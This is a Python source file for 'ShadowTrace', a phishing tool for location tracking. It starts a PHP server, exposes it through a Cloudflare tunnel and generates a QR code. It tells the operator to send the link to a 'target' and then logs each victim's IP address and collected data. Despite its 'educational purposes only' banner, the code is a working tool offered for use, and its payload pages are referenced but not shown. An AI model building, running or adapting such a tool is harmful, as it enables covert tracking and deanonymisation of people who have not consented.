#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import os
import sys
import subprocess
import time
import qrcode
from pyngrok import ngrok

class ShadowTrace:
    def __init__(self):
        self.public_url = None
        self.php_process = None
        self.cf_process = None
        
    def display_banner(self):
        """عرض شاشة الترحيب المحسنة"""
        os.system('clear')
        banner = """
\033[1;91m
    ███████ ██   ██  █████  ██████   ██████  ██     ██     ████████ ██████   █████   ██████  ███████ 
    ██      ██   ██ ██   ██ ██   ██ ██    ██ ██     ██        ██    ██   ██ ██   ██ ██       ██      
    ███████ ███████ ███████ ██   ██ ██    ██ ██  █  ██        ██    ██████  ███████ ██   ███ █████   
         ██ ██   ██ ██   ██ ██   ██ ██    ██ ██ ███ ██        ██    ██   ██ ██   ██ ██    ██ ██      
    ███████ ██   ██ ██   ██ ██████   ██████   ███ ███         ██    ██   ██ ██   ██  ██████  ███████ 

    ════════════════════════════════════════════════════════════════════════════════════════════════
    ╔══════════════════════════════════════════════════════════════════════════════════════════════╗
    ║          Advanced Location Tracking System                      SHADOW  TRACE                ║
    ║          FOR EDUCATIONAL PURPOSES ONLY                            GPS LOCATOR                ║
    ╠══════════════════════════════════════════════════════════════════════════════════════════════╣
    ║          ShadowTrace v2.0 - Professional GPS Tracking & Information Gathering                ║
    ║            Developed for Cybersecurity Research & Educational Purposes Only                  ║
    ║                 dvanced phishing simulation tool for location tracking                       ║
    ╚══════════════════════════════════════════════════════════════════════════════════════════════╝                                                                   
\033[0m
        """
        print(banner)
        print()
    def display_main_menu(self):
        """عرض القائمة الرئيسية المحسنة"""
        print("\n\033[1;96m   ╔═════════════════════════════════════════════════════════════════════════════════════════════════╗")
        print("   ║                                           📋 MAIN MENU                                          ║")
        print("   ╠═════════════════════════════════════════════════════════════════════════════════════════════════╣")
        print("   ║ 1. 📍 Start Tracking System                                                                     ║")
        print("   ║ 2. 📊 View Collected Data                                                                       ║") 
        print("   ║ 3. 🗑️  Delete QR Code                                                                            ║")
        print("   ║ 4. 🔄 Reset Tool                                                                                ║")
        print("   ║ 5. 🛑 Stop All Services                                                                         ║")
        print("   ║ 6. 💀 Exit ShadowTrace                                                                          ║")
        print("   \033[1;96m╚═════════════════════════════════════════════════════════════════════════════════════════════════╝\033[0m")
    
    def show_collected_data(self):
        """عرض البيانات المجمعة من data.txt بطريقة احترافية"""
        if not os.path.exists('data.txt'):
            print("\n\033[1;33m📭 No collected data found yet\033[0m")
            return
        
        print("\n\033[1;95m   ╔═════════════════════════════════════════════════════════════════════════════════════════════════╗")
        print("   ║                                            📊 COLLECTED DATA                                      ║")
        print("   ╠═════════════════════════════════════════════════════════════════════════════════════════════════╣\033[0m")
        
        try:
            with open('data.txt', 'r', encoding='utf-8') as f:
                content = f.read().strip()
                if content:
                    # تقسيم المحتوى إلى أسطر وعرضها بشكل منظم
                    lines = content.split('\n')
                    for line in lines:
                        if line.strip():
                            if any(keyword in line for keyword in ['📍', '🎯', '📅', '🌐', '💻']):
                                print(f"\033[1;97m   ║ {line:<115} ║\033[0m")
                            elif '══' in line or '──' in line:
                                print(f"\033[1;90m   ║ {line:<115} ║\033[0m")
                            else:
                                print(f"\033[1;37m   ║ {line:<115} ║\033[0m")
                else:
                    print("\033[1;33m   ║ 📭 File exists but is empty                                                                          ║\033[0m")
        except Exception as e:
            print(f"\033[1;31m   ║ ❌ Error reading file: {e}                                                                       ║\033[0m")
        
        print("\033[1;95m   ╚═════════════════════════════════════════════════════════════════════════════════════════════════╝\033[0m")
    
    def delete_qrcode(self):
        """مسح صورة الباركود"""
        print("\n\033[1;33m🔄 Deleting QR Code...\033[0m")
        if os.path.exists('qrcode.png'):
            os.remove('qrcode.png')
            print("\033[1;32m✅ QR Code image deleted successfully\033[0m")
        else:
            print("\033[1;33m📭 No QR Code image found to delete\033[0m")
    
    def reset_tool(self):
        """إعادة تعيين الأداة وحذف جميع الملفات"""
        print("\n\033[1;33m🔄 Resetting ShadowTrace Tool...\033[0m")
        
        # إيقاف الخدمات أولاً
        self.stop_services()
        
        # قائمة الملفات للحذف
        files_to_delete = [
            'data.txt', 'ip.txt', 'qrcode.png', 'cloudflared',
            'saved.ip.txt', 'targetreport.txt'
        ]
        
        deleted_count = 0
        for file in files_to_delete:
            if os.path.exists(file):
                try:
                    os.remove(file)
                    print(f"\033[1;32m🗑️  Deleted: {file}\033[0m")
                    deleted_count += 1
                except Exception as e:
                    print(f"\033[1;31m❌ Error deleting {file}: {e}\033[0m")
        
        print(f"\033[1;32m✅ Reset completed - {deleted_count} files deleted\033[0m")
    
    def check_dependencies(self):
        """التحقق من التبعيات المطلوبة"""
        required = ['php']
        for dep in required:
            try:
                subprocess.run([dep, '--version'], capture_output=True, check=True)
            except:
                print(f"\033[1;31m❌ Required dependency missing: {dep}\033[0m")
                print("\033[1;37m🔧 On Kali Linux: sudo apt install php\033[0m")
                return False
        return True
    
    def stop_services(self):
        """إيقاف جميع الخدمات"""
        print("\n\033[1;33m🛑 Stopping all services...\033[0m")
        os.system('pkill -f php 2>/dev/null')
        os.system('pkill -f cloudflared 2>/dev/null')
        os.system('pkill -f ngrok 2>/dev/null')
        time.sleep(2)
        print("\033[1;32m✅ All services stopped\033[0m")
    
    def cleanup_environment(self):
        """تنظيف البيئة قبل التشغيل"""
        print("\033[1;33m🧹 Cleaning environment...\033[0m")
        
        # إيقاف الخدمات أولاً
        self.stop_services()
        
        # حذف الملفات المؤقتة
        temp_files = ['ip.txt', 'data.txt']
        for temp_file in temp_files:
            if os.path.exists(temp_file):
                try:
                    os.remove(temp_file)
                except:
                    pass
        
        # التأكد من وجود الملفات الأساسية
        required_files = ['template.php', 'ip.php', 'webhook.php', 'payload.js', 'index.html']
        missing_files = []
        for file in required_files:
            if not os.path.exists(file):
                missing_files.append(file)
        
        if missing_files:
            print(f"\033[1;31m❌ Missing files: {', '.join(missing_files)}\033[0m")
            return False
        
        # إنشاء ملفات جديدة إذا لزم الأمر
        open('data.txt', 'a').close()
        open('ip.txt', 'a').close()
        
        print("\033[1;32m✅ Environment cleaned successfully\033[0m")
        return True
    
    def extract_target_ip(self):
        """استخراج وعرض IP الهدف"""
        try:
            with open('ip.txt', 'r', encoding='utf-8') as f:
                ip_content = f.read()
                ip_lines = [line for line in ip_content.split('\n') if 'IP:' in line]
                if ip_lines:
                    ip = ip_lines[0].replace('IP:', '').strip()
                    print(f"\n\033[1;32m🎯 Target IP Collected: {ip}\033[0m")
                    
                    # حفظ في ملف الأرشيف
                    with open('saved.ip.txt', 'a', encoding='utf-8') as archive:
                        archive.write(ip_content + '\n' + '='*50 + '\n')
                    
                    return True
        except FileNotFoundError:
            pass
        return False
    
    def monitor_targets(self):
        """مراقبة ظهور الضحايا"""
        print("\n\033[1;36m🎯 Waiting for targets... (Press Ctrl+C to stop monitoring)\033[0m")
        
        try:
            while True:
                if os.path.exists('ip.txt'):
                    print("\n\033[1;32m" + "🎯" * 30)
                    print("✅ New Target! Link opened successfully")
                    print("🎯" * 30 + "\033[0m")
                    
                    if self.extract_target_ip():
                        # عرض البيانات الحديثة
                        if os.path.exists('data.txt') and os.path.getsize('data.txt') > 0:
                            print("\n\033[1;35m📄 Latest collected data:\033[0m")
                            os.system('tail -n 25 data.txt 2>/dev/null')
                    
                    # حذف الملف المؤقت للمراقبة المستمرة
                    try:
                        os.remove('ip.txt')
                    except:
                        pass
                    
                    print("\n\033[1;36m🎯 Continuing to wait for more targets...\033[0m")
                
                time.sleep(2)
                
        except KeyboardInterrupt:
            print("\n\033[1;33m🛑 Monitoring stopped\033[0m")
    
    def download_cloudflared(self):
        """تحميل cloudflared إذا لم يكن موجوداً"""
        if os.path.exists('cloudflared'):
            print("\033[1;32m✅ cloudflared already exists\033[0m")
            os.chmod('cloudflared', 0o755)
            return True
        
        print("\033[1;33m📥 Downloading cloudflared...\033[0m")
        
        arch = os.uname().machine
        base_url = "https://github.com/cloudflare/cloudflared/releases/latest/download/"
        
        if 'arm' in arch:
            url = base_url + "cloudflared-linux-arm"
        elif 'aarch64' in arch:
            url = base_url + "cloudflared-linux-arm64"
        elif 'x86_64' in arch:
            url = base_url + "cloudflared-linux-amd64"
        else:
            url = base_url + "cloudflared-linux-386"
        
        try:
            result = subprocess.run(['wget', '--no-check-certificate', url, '-O', 'cloudflared'], 
                                  capture_output=True, text=True)
            if result.returncode == 0:
                os.chmod('cloudflared', 0o755)
                print("\033[1;32m✅ cloudflared downloaded successfully\033[0m")
                return True
            else:
                print("\033[1;31m❌ Failed to download cloudflared\033[0m")
                return False
        except Exception as e:
            print(f"\033[1;31m❌ Download error: {e}\033[0m")
            return False
    
    def start_cloudflare_tunnel(self):
        """تشغيل نفق Cloudflare"""
        if not self.download_cloudflared():
            return None
        
        print("\033[1;33m🚀 Starting local PHP server...\033[0m")
        # تشغيل PHP في الخلفية
        self.php_process = subprocess.Popen(['php', '-S', '127.0.0.1:3333'], 
                                         stdout=subprocess.DEVNULL, 
                                         stderr=subprocess.DEVNULL)
        
        time.sleep(3)
        
        print("\033[1;33m🌐 Starting Cloudflare tunnel...\033[0m")
        # تشغيل cloudflared في الخلفية
        self.cf_process = subprocess.Popen(['./cloudflared', 'tunnel', '-url', '127.0.0.1:3333'], 
                                        stdout=subprocess.PIPE, 
                                        stderr=subprocess.PIPE,
                                        text=True)
        
        print("\033[1;33m⏳ Waiting for link generation... (may take 10-15 seconds)\033[0m")
        time.sleep(12)
        
        # البحث عن الرابط في output cloudflared
        link = None
        try:
            for _ in range(20):
                line = self.cf_process.stderr.readline()
                if not line:
                    time.sleep(1)
                    continue
                if '.trycloudflare.com' in line:
                    words = line.split()
                    for word in words:
                        if word.startswith('https://') and '.trycloudflare.com' in word:
                            link = word.strip()
                            link = link.split()[0] if ' ' in link else link
                            break
                if link:
                    break
                time.sleep(1)
        except:
            pass
        
        if link:
            print(f"\033[1;32m🔗 Public URL: {link}\033[0m")
            return link
        else:
            print("\033[1;31m❌ Failed to create Cloudflare tunnel\033[0m")
            if self.cf_process:
                self.cf_process.terminate()
            if self.php_process:
                self.php_process.terminate()
            return None
    
    def start_local_server(self):
        """تشغيل سيرفر محلي"""
        print("\033[1;33m🚀 Starting local PHP server on port 8080...\033[0m")
        
        # تشغيل PHP في الخلفية
        self.php_process = subprocess.Popen(['php', '-S', '127.0.0.1:8080'], 
                                       stdout=subprocess.DEVNULL, 
                                       stderr=subprocess.DEVNULL)
        
        print("\033[1;32m🔗 Local URL: http://127.0.0.1:8080\033[0m")
        return "http://127.0.0.1:8080"
    
    def generate_qrcode(self, url):
        """إنشاء باركود للرابط"""
        try:
            qr = qrcode.QRCode(
                version=1,
                error_correction=qrcode.constants.ERROR_CORRECT_L,
                box_size=10,
                border=4,
            )
            qr.add_data(url)
            qr.make(fit=True)
            
            qr.make_image(fill_color="black", back_color="white").save('qrcode.png')
            print("\033[1;32m📱 QR Code generated: qrcode.png\033[0m")
        except Exception as e:
            print(f"\033[1;31m❌ Error generating QR code: {e}\033[0m")
    
    def start_tracking(self):
        """بدء نظام التتبع"""
        if not self.cleanup_environment():
            return
        
        # اختيار نوع السيرفر
        choice = input("\n\033[1;36m🎯 Use Cloudflare Tunnel? [Y/n] (default: Y): \033[0m").strip().lower()
        
        if choice in ['', 'y', 'yes']:
            print("\n\033[1;33m🌐 Setting up Cloudflare Tunnel...\033[0m")
            link = self.start_cloudflare_tunnel()
        else:
            print("\n\033[1;33m💻 Setting up Local Server...\033[0m")
            link = self.start_local_server()
        
        if link:
            print(f"\n\033[1;32m✅ Ready for tracking!\033[0m")
            print(f"\033[1;37m🔗 Send this link to target: {link}\033[0m")
            
            # إنشاء باركود
            self.generate_qrcode(link)
            print("\n\033[1;36m📊 Data will be collected automatically when link is opened...\033[0m")
            print("\033[1;36m🎯 Data will be displayed here as soon as collected\033[0m")
            
            # بدء المراقبة
            self.monitor_targets()
        else:
            print("\033[1;31m❌ Failed to start server\033[0m")
    
    def run(self):
        """الدالة الرئيسية لتشغيل الأداة"""
        try:
            self.display_banner()
            
            if not self.check_dependencies():
                return
            
            while True:
                self.display_main_menu()
                choice = input("\n\033[1;36m🎯 Select option [1-6]: \033[0m").strip()
                
                if choice == '1':
                    self.start_tracking()
                elif choice == '2':
                    self.show_collected_data()
                elif choice == '3':
                    self.delete_qrcode()
                elif choice == '4':
                    self.reset_tool()
                elif choice == '5':
                    self.stop_services()
                    print("\n\033[1;32m✅ All services stopped\033[0m")
                elif choice == '6':
                    print("\n\033[1;32m👋 Exiting ShadowTrace...\033[0m")
                    self.stop_services()
                    break
                else:
                    print("\n\033[1;31m❌ Invalid option! Please choose from 1 to 6\033[0m")
                
                if choice != '1':  # لا تطلب Enter إذا كان المستخدم في وضع المراقبة
                    input("\n\033[1;37m↵ Press Enter to continue...\033[0m")
                
        except KeyboardInterrupt:
            print("\n\n\033[1;33m🛑 Stopping ShadowTrace...\033[0m")
            self.stop_services()
        except Exception as e:
            print(f"\n\033[1;31m❌ Unexpected error: {e}\033[0m")
            self.stop_services()

if __name__ == "__main__":
    # التحقق من المكتبات المطلوبة
    try:
        import qrcode
        from pyngrok import ngrok
    except ImportError as e:
        print(f"\033[1;31m❌ Required libraries missing: {e}\033[0m")
        print("\033[1;37m🔧 Install using:\033[0m")
        print("\033[1;37mpip install qrcode[pil] pyngrok\033[0m")
        sys.exit(1)
    
    # تشغيل الأداة
    tracker = ShadowTrace()
    tracker.run()